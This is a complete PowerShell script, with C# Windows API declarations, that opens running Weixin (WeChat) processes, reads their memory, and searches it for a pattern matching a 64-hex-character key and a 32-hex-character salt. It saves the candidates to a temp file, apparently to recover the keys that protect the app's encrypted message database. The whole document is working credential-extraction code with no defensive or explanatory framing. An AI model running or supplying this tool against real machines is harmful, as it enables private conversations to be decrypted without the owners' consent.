$ErrorActionPreference = 'Stop'

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;

public static class WinMemFull {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool CloseHandle(IntPtr hObject);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern int VirtualQueryEx(IntPtr hProcess, IntPtr lpAddress, out MEMORY_BASIC_INFORMATION lpBuffer, uint dwLength);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int dwSize, out int lpNumberOfBytesRead);

    [StructLayout(LayoutKind.Sequential)]
    public struct MEMORY_BASIC_INFORMATION {
        public IntPtr BaseAddress;
        public IntPtr AllocationBase;
        public uint AllocationProtect;
        public IntPtr RegionSize;
        public uint State;
        public uint Protect;
        public uint Type;
    }
}
'@

function Get-ReadableRegions {
    param([IntPtr]$ProcessHandle, [long]$MaxRegions = 100000)
    $regions = [System.Collections.Generic.List[object]]::new()
    $address = [IntPtr]::Zero
    $regionSize = [UIntPtr]::new([uint32]200)
    $info = New-Object 'WinMemFull+MEMORY_BASIC_INFORMATION'
    while ($true) {
        $result = [WinMemFull]::VirtualQueryEx($ProcessHandle, $address, [ref]$info, [uint32]200)
        if ($result -eq 0) { break }
        if ($info.State -eq 0x1000 -and ($info.Protect -band 0x66) -gt 0 -and $info.RegionSize.ToInt64() -gt 0) {
            $regions.Add([PSCustomObject]@{
                Address = [long]$info.BaseAddress
                Size = [long]$info.RegionSize
                Protect = $info.Protect
                Type = $info.Type
            })
            if ($regions.Count -ge $MaxRegions) { break }
        }
        $next = [long]$info.BaseAddress + [long]$info.RegionSize
        if ($next -le [long]$address) { break }
        $address = [IntPtr]$next
    }
    return $regions
}

function Search-KeySaltPatterns {
    param([byte[]]$Bytes)
    if ($null -eq $Bytes -or $Bytes.Length -lt 98) { return @() }
    $found = [System.Collections.Generic.List[string]]::new()
    $hex = [byte[]](48..57 + 97..102 + 65..70)
    for ($i = 0; $i -le $Bytes.Length - 98; $i++) {
        if ($Bytes[$i] -ne 0x78 -or $Bytes[$i+1] -ne 0x27) { continue }
        $start = $i + 2
        $hexLen = 0
        while (($start + $hexLen) -lt $Bytes.Length) {
            $b = $Bytes[$start + $hexLen]
            $isHex = ($b -ge 0x30 -and $b -le 0x39) -or ($b -ge 0x61 -and $b -le 0x66) -or ($b -ge 0x41 -and $b -le 0x46)
            if (-not $isHex) { break }
            $hexLen++
        }
        if ($hexLen -ge 96) {
            $key = [System.Text.Encoding]::ASCII.GetString($Bytes, $start, 64)
            $salt = [System.Text.Encoding]::ASCII.GetString($Bytes, $start + 64, 32)
            $found.Add($key + '|' + $salt)
            $i = $start + 95
        }
    }
    return $found
}

$outFile = Join-Path $env:TEMP 'weixin_key_candidates.txt'
$all = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
$pids = @(Get-Process Weixin -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Id)
foreach ($pidValue in $pids) {
    $handle = [WinMemFull]::OpenProcess(0x0418, $false, $pidValue)
    if ($handle -eq [IntPtr]::Zero) {
        Write-Output ("PID {0}: OpenProcess failed ({1})" -f $pidValue, [Runtime.InteropServices.Marshal]::GetLastWin32Error())
        continue
    }
    try {
        $regions = Get-ReadableRegions -ProcessHandle $handle
        $scanned = 0
        foreach ($region in $regions) {
            $size = [Math]::Min($region.Size, 32MB)
            $buffer = New-Object byte[] $size
            $read = 0
            $ok = [WinMemFull]::ReadProcessMemory($handle, [IntPtr]$region.Address, $buffer, $size, [ref]$read)
            if ($ok -and $read -gt 0) {
                $scanned += $read
                $chunk = $buffer
                if ($read -lt $size) { [Array]::Resize([ref]$chunk, $read) }
                foreach ($hit in (Search-KeySaltPatterns -Bytes $chunk)) {
                    [void]$all.Add($hit)
                }
            }
        }
        Write-Output ("PID {0}: regions={1}, scannedBytes={2}, keySaltCandidates={3}" -f $pidValue, $regions.Count, $scanned, $all.Count)
    }
    finally {
        [void][WinMemFull]::CloseHandle($handle)
    }
}

$all | Set-Content -LiteralPath $outFile -Encoding ascii
Write-Output ("WROTE {0} total={1}" -f $outFile, $all.Count)
